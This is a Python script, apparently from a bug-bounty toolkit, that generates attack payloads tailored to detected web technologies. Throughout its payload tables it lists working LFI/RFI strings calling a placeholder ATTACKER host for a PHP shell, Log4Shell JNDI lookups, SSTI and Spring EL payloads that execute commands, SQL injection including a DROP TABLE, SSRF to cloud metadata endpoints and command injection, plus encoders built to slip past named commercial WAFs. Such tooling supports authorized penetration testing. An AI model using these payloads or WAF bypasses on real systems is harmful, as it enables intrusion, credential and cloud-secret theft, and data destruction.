#!/usr/bin/env python3
"""
payload_gen.py — Context-Aware Payload Generator for Bug Bounty Testing
=======================================================================
Author  : Bug Bounty Workflow Suite
License : MIT (for authorized use only)

Features:
  - Accept technology detection output from recon-scan.sh as input
  - Generate payloads tailored to detected technology:
    * PHP: LFI/RFI chains, wrappers, deserialization
    * Java: JNDI injection, Spring EL, deserialization
    * Node.js: prototype pollution, SSRF, path traversal
    * Python: SSTI (Jinja2/Mako), pickle deserialization, SSRF
    * .NET: ViewState deserialization, MAC bypass, path traversal
  - WAF bypass encoding: URL (single/double), Unicode, HTML entities,
    base64, null bytes, comments
  - Generate nuclei-compatible YAML templates from payloads
  - Custom wordlist generation: combine discovered parameters with
    technology-specific values

Usage:
  payload_gen.py --tech tech-detect.json
  payload_gen.py --tech tech-detect.json --type ssrf
  payload_gen.py --tech tech-detect.json --waf cloudflare
  payload_gen.py --tech tech-detect.json --nuclei
  payload_gen.py --tech tech-detect.json --wordlist

LEGAL: Only use against targets you have explicit written authorization to test.
"""

from __future__ import annotations

import argparse
import base64
import json
import os
import sys
import urllib.parse
from dataclasses import dataclass, field, asdict
from typing import Any

try:
    from rich.console import Console
    from rich.table import Table
    from rich.panel import Panel
    HAS_RICH = True
    console = Console()
except ImportError:
    HAS_RICH = False
    console = None

import logging
logging.basicConfig(level=logging.INFO, format="[%(levelname)s] %(message)s")
log = logging.getLogger("payload_gen")


# ═════════════════════════════════════════════════════════════════════════════
# PAYLOAD DATABASES
# ═════════════════════════════════════════════════════════════════════════════

PAYLOAD_DB: dict[str, dict[str, list[str]]] = {
    "php": {
        "lfi": [
            "../../../../etc/passwd",
            "../../../../etc/passwd%00",
            "....//....//....//etc/passwd",
            "php://filter/convert.base64-encode/resource=index",
            "php://filter/read=convert.base64-encode/resource=/etc/passwd",
            "php://input",
            "data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7",
            "expect://id",
            "php://filter/zlib.deflate/resource=/etc/passwd",
            "/proc/self/environ",
            "/var/log/apache2/access.log",
            "../../../../usr/local/etc/php/php.ini",
        ],
        "rfi": [
            "http://ATTACKER/shell.php",
            "http://ATTACKER/shell.php%00",
            "\\ATTACKER\\share\\shell.php",
        ],
        "deser": [
            'O:8:"stdClass":0:{}',
            'a:2:{i:0;s:4:"test";i:1;s:3:"cmd";}',
            'O:8:"stdClass":1:{s:4:"test";s:6:"system";}',
        ],
        "ssti": [
            "{{7*7}}",
            "${7*7}",
            "{{phpinfo()}}",
            "{{system('id')}}",
            "{%7*7%}",
        ],
        "rce": [
            "; id",
            "| id",
            "$(id)",
            "`id`",
            "; cat /etc/passwd",
            "| cat /etc/passwd",
            "$(cat /etc/passwd)",
        ],
    },
    "java": {
        "jndi": [
            "${jndi:ldap://ATTACKER/a}",
            "${jndi:rmi://ATTACKER/a}",
            "${jndi:ldaps://ATTACKER/a}",
            "${jndi:dns://ATTACKER/a}",
            "${jndi:ldap://ATTACKER/a}",
            "${${lower:j}ndi:ldap://ATTACKER/a}",
            "${${lower:j}${lower:n}${lower:d}${lower:i}:ldap://ATTACKER/a}",
        ],
        "spring_el": [
            "#{7*7}",
            "#{T(java.lang.Runtime).getRuntime().exec('id')}",
            "#{T(Runtime).getRuntime().exec('id')}",
            "*{7*7}",
            "*{T(java.lang.Runtime).getRuntime().exec('id')}",
        ],
        "deser": [
            "rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcAUH2sHDFmDRAwACRgAKbG9hZEZhY3RvckkACXRocmVzaG9sZHhw",
            "aced0005737200176a6176612e7574696c2e5072696f72697479517565756594",
        ],
        "ssti": [
            "#{7*7}",
            "*{7*7}",
            "#{T(java.lang.Math).random()}",
            "{{7*7}}",
        ],
    },
    "nodejs": {
        "proto_pollution": [
            "__proto__[polluted]=yes",
            "constructor[prototype][polluted]=yes",
            "__proto__.polluted=yes",
            "constructor.prototype.polluted=yes",
            '{"__proto__":{"polluted":"yes"}}',
            "x[__proto__][polluted]=yes",
        ],
        "ssrf": [
            "http://169.254.169.254/latest/meta-data/",
            "http://metadata.google.internal/computeMetadata/v1/",
            "http://100.100.100.200/latest/meta-data/",
            "http://127.0.0.1:22/",
            "http://127.0.0.1:6379/",
            "http://[::1]:22/",
            "http://0x7f000001/",
            "http://0177.0.0.1/",
            "http://0.0.0.0/",
        ],
        "path_traversal": [
            "../../../etc/passwd",
            "..\\..\\..\\windows\\system32\\config\\sam",
            "....//....//....//etc/passwd",
            "/../../../etc/passwd",
            "..%2f..%2f..%2fetc%2fpasswd",
            "..%252f..%252f..%252fetc%252fpasswd",
        ],
        "ssti": [
            "{{7*7}}",
            "#{7*7}",
            "${7*7}",
            "{{constructor.constructor('return process')().mainModule.require('child_process').exec('id')}",
        ],
    },
    "python": {
        "ssti": [
            "{{7*7}}",
            "{{config}}",
            "{{config.__class__.__init__.__globals__}}",
            "{{''.__class__.__mro__[1].__subclasses__()}}",
            "{{config.__class__.__init__.__globals__['os'].popen('id').read()}}",
            "{{lipsum.__globals__['os'].popen('id').read()}}",
            "{{cycler.__init__.__globals__.os.popen('id').read()}}",
            "{%import os%}{{os.popen('id').read()}}",
            "${7*7}",
            "#{7*7}",
        ],
        "deser": [
            "gASVBwAAAAAAAACMBHRlc3SULg==",
            "gASVLgAAAAAAAAB9lCiMBHRlc3SULg==",
        ],
        "ssrf": [
            "http://169.254.169.254/latest/meta-data/",
            "http://metadata.google.internal/computeMetadata/v1/",
            "http://127.0.0.1:5000/",
            "file:///etc/passwd",
            "dict://127.0.0.1:6379/INFO",
            "gopher://127.0.0.1:6379/_INFO",
        ],
        "rce": [
            "; id",
            "| id",
            "$(id)",
            "`id`",
            "__import__('os').system('id')",
        ],
    },
    "dotnet": {
        "viewstate": [
            "/wEPDwUKMTY1NDUyMjQ3Ng9kFgJmD2QWAgIDD2QWAgIBD2QWAmYPZBYC",
            "/wEPDwUKMTY1NDUyMjQ3Ng9kFgJmD2QWAgIDD2QWAgIBDxYCHgV2YWx1ZQVGVGVzdGRk",
        ],
        "viewstate_mac_bypass": [
            "__VIEWSTATE=/wEPDwUKMTY1NDUyMjQ3Ng9kFgJmD2QWAgIDD2QWAgIBD2QWAmYPZBYC&__VIEWSTATEMACGENERATOR=",
        ],
        "path_traversal": [
            "..\\..\\..\\windows\\system32\\config\\sam",
            "..\\..\\..\\windows\\repair\\sam",
            "C:\\Windows\\System32\\config\\sam",
            "..\\..\\..\\inetpub\\wwwroot\\web.config",
            "../../../../etc/passwd",
        ],
        "deser": [
            "AAEAAD/XCAAAAAAAAAX/AP8A",  # ViewState deserialization marker
        ],
        "xss": [
            "{{7*7}}",
            "<%:7*7%>",
            "@(7*7)",
        ],
    },
}

# Cross-technology payloads by vulnerability type
CROSS_PAYLOADS: dict[str, list[str]] = {
    "sqli": [
        "' OR '1'='1",
        "' OR 1=1--",
        "\" OR \"\"=\"",
        "1' UNION SELECT NULL--",
        "1' UNION SELECT NULL,NULL--",
        "1' ORDER BY 1--",
        "' AND 1=CONVERT(int,(SELECT @@version))--",
        "admin'--",
        "1; DROP TABLE users--",
        "' WAITFOR DELAY '0:0:5'--",
        "1' AND SLEEP(5)--",
        "' OR 1=1 LIMIT 1 OFFSET 0--",
    ],
    "xss": [
        "<script>alert(1)</script>",
        "<img src=x onerror=alert(1)>",
        "<svg onload=alert(1)>",
        "javascript:alert(1)",
        "'\"><script>alert(1)</script>",
        "<body onload=alert(1)>",
        "<input onfocus=alert(1) autofocus>",
        "{{7*7}}",
        "${7*7}",
        "<details open ontoggle=alert(1)>",
    ],
    "ssrf": [
        "http://169.254.169.254/latest/meta-data/",
        "http://metadata.google.internal/computeMetadata/v1/",
        "http://127.0.0.1/",
        "http://[::1]/",
        "http://0x7f000001/",
        "http://0177.0.0.1/",
        "http://0.0.0.0/",
        "file:///etc/passwd",
        "gopher://127.0.0.1:6379/_INFO",
        "dict://127.0.0.1:6379/INFO",
    ],
    "lfi": [
        "../../../../etc/passwd",
        "../../../../etc/passwd%00",
        "....//....//....//etc/passwd",
        "/proc/self/environ",
        "php://filter/convert.base64-encode/resource=index",
        "/var/log/apache2/access.log",
        "../../../../windows/system32/config/sam",
    ],
    "ssti": [
        "{{7*7}}",
        "#{7*7}",
        "${7*7}",
        "{7*7}",
        "{{config}}",
        "{{self.__class__.__mro__}}",
    ],
    "rce": [
        "; id",
        "| id",
        "$(id)",
        "`id`",
        "& id",
        "&& id",
        "|| id",
        "\nid",
    ],
    "proto": [
        "__proto__[polluted]=yes",
        "constructor[prototype][polluted]=yes",
        '{"__proto__":{"polluted":"yes"}}',
    ],
    "deser": [
        'O:8:"stdClass":0:{}',
        "rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcA==",
        "gASVBwAAAAAAAACMBHRlc3SULg==",
    ],
}

# WAF bypass encodings
WAF_BYPASS = {
    "cloudflare": {
        "name": "Cloudflare",
        "encodings": ["double_url", "unicode", "html_entity", "null_byte", "comment_break"],
    },
    "akamai": {
        "name": "Akamai",
        "encodings": ["double_url", "unicode", "base64_param", "null_byte"],
    },
    "imperva": {
        "name": "Imperva/Incapsula",
        "encodings": ["unicode", "html_entity", "comment_break", "null_byte"],
    },
}


# ═════════════════════════════════════════════════════════════════════════════
# ENCODING ENGINE
# ═════════════════════════════════════════════════════════════════════════════

def encode_single_url(s: str) -> str:
    return urllib.parse.quote(s, safe="")


def encode_double_url(s: str) -> str:
    return urllib.parse.quote(urllib.parse.quote(s, safe=""), safe="")


def encode_unicode(s: str) -> str:
    return "".join(f"\\u{ord(c):04x}" if ord(c) > 127 or c in "<>\"'=/(){}[];|" else c for c in s)


def encode_html_entity(s: str) -> str:
    return "".join(f"&#{ord(c)};" if c in "<>\"'=/(){}[];|" else c for c in s)


def encode_base64_param(s: str) -> str:
    return base64.b64encode(s.encode()).decode()


def encode_null_byte(s: str) -> str:
    return s.replace("'", "%00'").replace('"', '%00"')


def encode_comment_break(s: str) -> str:
    """Insert inline comments to break pattern matching."""
    result = []
    for i, c in enumerate(s):
        result.append(c)
        if i % 4 == 3 and c.isalpha():
            result.append("/**/")
    return "".join(result)


ENCODER_MAP = {
    "single_url": ("URL Encoded (single)", encode_single_url),
    "double_url": ("URL Encoded (double)", encode_double_url),
    "unicode": ("Unicode Escaped", encode_unicode),
    "html_entity": ("HTML Entities", encode_html_entity),
    "base64_param": ("Base64 Parameter", encode_base64_param),
    "null_byte": ("Null Byte Injection", encode_null_byte),
    "comment_break": ("Comment Break", encode_comment_break),
}


# ═════════════════════════════════════════════════════════════════════════════
# PAYLOAD GENERATOR
# ═════════════════════════════════════════════════════════════════════════════

@dataclass
class Payload:
    original: str
    encoded: str
    encoding: str
    vuln_type: str
    technology: str
    waf_bypass: str = ""


class PayloadGenerator:
    """Context-aware payload generator."""

    def __init__(self, tech_data: dict):
        self.tech_data = tech_data
        self.technologies = self._detect_tech()
        self.payloads: list[Payload] = []

    def _detect_tech(self) -> list[str]:
        """Extract detected technologies from recon data."""
        techs: set[str] = set()

        # From nuclei tech-detect format
        for f in self.tech_data.get("findings", []):
            name = f.get("name", f.get("type", "")).lower()
            for key in PAYLOAD_DB:
                if key in name:
                    techs.add(key)

        # From raw tech field
        for t in self.tech_data.get("technologies", []):
            name = t.get("name", str(t)).lower() if isinstance(t, dict) else str(t).lower()
            for key in PAYLOAD_DB:
                if key in name:
                    techs.add(key)

        # From headers
        headers = self.tech_data.get("headers", {})
        server = str(headers.get("server", "")).lower()
        if "php" in server or "x-powered-by: php" in str(headers.get("x-powered-by", "")).lower():
            techs.add("php")
        if "asp.net" in server:
            techs.add("dotnet")
        if "express" in server or "node" in server:
            techs.add("nodejs")

        if not techs:
            techs = {"php", "nodejs"}  # Default fallback
            log.warning("[PayloadGen] No specific tech detected, using default set")

        return list(techs)

    def generate(self, vuln_type: str = "", waf: str = "") -> list[Payload]:
        """Generate payloads for detected technologies."""
        self.payloads = []

        for tech in self.technologies:
            tech_payloads = PAYLOAD_DB.get(tech, {})

            if vuln_type:
                # Specific type requested
                if vuln_type in tech_payloads:
                    for p in tech_payloads[vuln_type]:
                        self._add_payload(p, vuln_type, tech, waf)
                if vuln_type in CROSS_PAYLOADS:
                    for p in CROSS_PAYLOADS[vuln_type]:
                        self._add_payload(p, vuln_type, "generic", waf)
            else:
                # All types for this tech
                for vtype, plist in tech_payloads.items():
                    for p in plist:
                        self._add_payload(p, vtype, tech, waf)

        # Deduplicate by original payload
        seen: set[str] = set()
        unique: list[Payload] = []
        for p in self.payloads:
            key = f"{p.original}:{p.encoding}"
            if key not in seen:
                seen.add(key)
                unique.append(p)
        self.payloads = unique
        log.info(f"[PayloadGen] Generated {len(self.payloads)} payloads for {self.technologies}")
        return self.payloads

    def _add_payload(self, raw: str, vuln_type: str, tech: str, waf: str) -> None:
        """Add a payload with its encoded variants."""
        # Original
        self.payloads.append(Payload(raw, raw, "none", vuln_type, tech, waf))

        # WAF-specific encodings
        if waf and waf in WAF_BYPASS:
            for enc_name in WAF_BYPASS[waf]["encodings"]:
                if enc_name in ENCODER_MAP:
                    _, encoder = ENCODER_MAP[enc_name]
                    try:
                        encoded = encoder(raw)
                        self.payloads.append(Payload(raw, encoded, enc_name, vuln_type, tech, waf))
                    except Exception:
                        pass
        else:
            # Add common encodings
            for enc_name in ["single_url", "double_url", "unicode"]:
                if enc_name in ENCODER_MAP:
                    _, encoder = ENCODER_MAP[enc_name]
                    try:
                        encoded = encoder(raw)
                        self.payloads.append(Payload(raw, encoded, enc_name, vuln_type, tech, ""))
                    except Exception:
                        pass

    def generate_nuclei_templates(self) -> list[dict]:
        """Generate nuclei-compatible YAML templates from payloads."""
        templates: list[dict] = []
        by_type: dict[str, list[Payload]] = {}
        for p in self.payloads:
            by_type.setdefault(p.vuln_type, []).append(p)

        for vtype, payloads in by_type.items():
            # Use only original payloads for templates
            originals = [p for p in payloads if p.encoding == "none"]
            if not originals:
                continue

            template = {
                "id": f"bb-workflow-{vtype}-detect",
                "info": {
                    "name": f"BB Workflow {vtype.upper()} Detection",
                    "author": "bb-workflow-suite",
                    "severity": "medium",
                    "tags": [vtype],
                },
                "http": [],
            }

            for p in originals[:5]:  # Limit to 5 per template
                template["http"].append({
                    "method": "GET",
                    "path": ['{{BaseURL}}/?param={{urlencode("' + p.original.replace('"', '\\"') + '")}}'],
                    "stop-at-first-match": True,
                    "matchers-condition": "or",
                    "matchers": [
                        {"type": "word", "words": ["root:", "uid=", "error", "syntax"]},
                        {"type": "status", "status": [500]},
                    ],
                })

            templates.append(template)

        return templates

    def generate_wordlist(self, discovered_params: list[str] | None = None) -> list[str]:
        """Generate a custom wordlist combining discovered params with tech-specific values."""
        wordlist: set[str] = set()

        # Tech-specific parameter names
        tech_params = {
            "php": ["file", "page", "include", "path", "doc", "document", "template",
                     "php", "content", "view", "lang", "show"],
            "java": ["class", "bean", "service", "action", "command", "endpoint",
                      "jndi", "lookup", "resource", "factory"],
            "nodejs": ["callback", "url", "next", "redirect", "return", "goto",
                        "dest", "destination", "output", "data"],
            "python": ["template", "tmpl", "render", "format", "input", "payload",
                        "exec", "eval", "code", "module"],
            "dotnet": ["__VIEWSTATE", "__EVENTVALIDATION", "asp", "page", "control",
                        "handler", "asmx", "aspx", "path", "file"],
        }

        for tech in self.technologies:
            wordlist.update(tech_params.get(tech, []))

        # Add common params
        wordlist.update(["id", "user", "admin", "debug", "test", "api", "token",
                         "key", "secret", "password", "query", "search", "cmd"])

        # Add discovered params
        if discovered_params:
            wordlist.update(discovered_params)

        # Add payload markers
        for vtype in ["sqli", "xss", "ssrf", "lfi", "ssti", "rce"]:
            for p in CROSS_PAYLOADS.get(vtype, [])[:3]:
                wordlist.add(p.replace(" ", ""))

        return sorted(wordlist)


# ═════════════════════════════════════════════════════════════════════════════
# REPORT OUTPUT
# ═════════════════════════════════════════════════════════════════════════════

def generate_html_report(payloads: list[Payload], output_path: str, tech: list[str]) -> None:
    """Generate HTML payload report."""
    rows = "".join(
        f'<tr><td>{p.technology}</td><td>{p.vuln_type}</td>'
        f'<td><code>{p.original[:60]}</code></td>'
        f'<td><code>{p.encoded[:80]}</code></td>'
        f'<td>{p.encoding}</td><td>{p.waf_bypass or "—"}</td></tr>'
        for p in payloads[:500]
    )
    html = f"""<!DOCTYPE html>
<html><head><title>Payload Generator Report</title>
<style>
body{{font-family:system-ui,sans-serif;margin:2rem;background:#1a1a2e;color:#e0e0e0}}
h1{{color:#00d4ff}}h2{{color:#ff6b6b;border-bottom:1px solid #333;padding-bottom:4px}}
table{{border-collapse:collapse;width:100%;margin:1rem 0}}
th,td{{border:1px solid #333;padding:6px 10px;text-align:left;font-size:0.8rem}}
th{{background:#16213e;color:#00d4ff}}tr:nth-child(even){{background:#0f3460}}
code{{background:#0a0a1a;padding:2px 4px;border-radius:3px;font-size:0.8rem}}
</style></head><body>
<h1>Payload Generator Report</h1>
<p>Technologies: {', '.join(tech)} | Total payloads: {len(payloads)}</p>
<table><tr><th>Tech</th><th>Type</th><th>Original</th><th>Encoded</th><th>Encoding</th><th>WAF</th></tr>
{rows}</table></body></html>"""
    with open(output_path, "w") as f:
        f.write(html)


# ═════════════════════════════════════════════════════════════════════════════
# MAIN
# ═════════════════════════════════════════════════════════════════════════════

def main() -> None:
    parser = argparse.ArgumentParser(
        description="Payload Generator — Context-aware payload generation",
        formatter_class=argparse.RawDescriptionHelpFormatter,
    )
    parser.add_argument("--tech", default=None, help="Technology detection JSON file (optional)")
    parser.add_argument("--type", dest="vuln_type",
                        choices=["ssrf", "sqli", "xss", "lfi", "ssti", "rce", "proto", "deser"],
                        help="Specific vulnerability type to generate payloads for")
    parser.add_argument("--waf", choices=list(WAF_BYPASS.keys()),
                        help="WAF to generate bypass payloads for")
    parser.add_argument("--nuclei", action="store_true", help="Generate nuclei YAML templates")
    parser.add_argument("--wordlist", action="store_true", help="Generate custom wordlist")
    parser.add_argument("--output", default="payloads", help="Output directory")

    args = parser.parse_args()
    os.makedirs(args.output, exist_ok=True)

    # Load tech data
    try:
        with open(args.tech) as f:
            tech_data = json.load(f)
    except Exception as exc:
        log.error(f"[PayloadGen] Failed to load tech file: {exc}")
        sys.exit(1)

    gen = PayloadGenerator(tech_data)
    payloads = gen.generate(vuln_type=args.vuln_type or "", waf=args.waf or "")

    # Save JSON
    json_data = {
        "technologies": gen.technologies,
        "vuln_type": args.vuln_type or "all",
        "waf": args.waf or "none",
        "total_payloads": len(payloads),
        "payloads": [asdict(p) for p in payloads],
    }
    json_path = os.path.join(args.output, "payloads.json")
    with open(json_path, "w") as f:
        json.dump(json_data, f, indent=2, default=str)

    # HTML report
    generate_html_report(payloads, os.path.join(args.output, "payloads.html"), gen.technologies)

    # Nuclei templates
    if args.nuclei:
        templates = gen.generate_nuclei_templates()
        tmpl_dir = os.path.join(args.output, "nuclei-templates")
        os.makedirs(tmpl_dir, exist_ok=True)
        for tmpl in templates:
            tmpl_path = os.path.join(tmpl_dir, f"{tmpl['id']}.json")
            with open(tmpl_path, "w") as f:
                json.dump(tmpl, f, indent=2, default=str)
        log.info(f"[PayloadGen] Generated {len(templates)} nuclei templates → {tmpl_dir}/")

    # Wordlist
    if args.wordlist:
        wordlist = gen.generate_wordlist()
        wl_path = os.path.join(args.output, "custom_wordlist.txt")
        with open(wl_path, "w") as f:
            f.write("\n".join(wordlist))
        log.info(f"[PayloadGen] Generated wordlist: {len(wordlist)} entries → {wl_path}")

    # Display
    if HAS_RICH:
        console.print(Panel(
            f"Technologies: [cyan]{', '.join(gen.technologies)}[/]\n"
            f"Type: [yellow]{args.vuln_type or 'all'}[/] | "
            f"WAF: [red]{args.waf or 'none'}[/]\n"
            f"Total payloads: [green]{len(payloads)}[/]",
            title="Payload Generator",
        ))
        # Show sample
        table = Table(title="Sample Payloads")
        table.add_column("Tech", style="cyan")
        table.add_column("Type", style="yellow")
        table.add_column("Payload", style="green", max_width=60)
        table.add_column("Encoding", style="dim")
        for p in payloads[:20]:
            table.add_row(p.technology, p.vuln_type, p.encoded[:60], p.encoding)
        console.print(table)
    else:
        print(f"Technologies: {', '.join(gen.technologies)}")
        print(f"Generated {len(payloads)} payloads → {args.output}/")
        for p in payloads[:10]:
            print(f"  [{p.technology}/{p.vuln_type}] {p.encoded[:80]}")


if __name__ == "__main__":
    main()
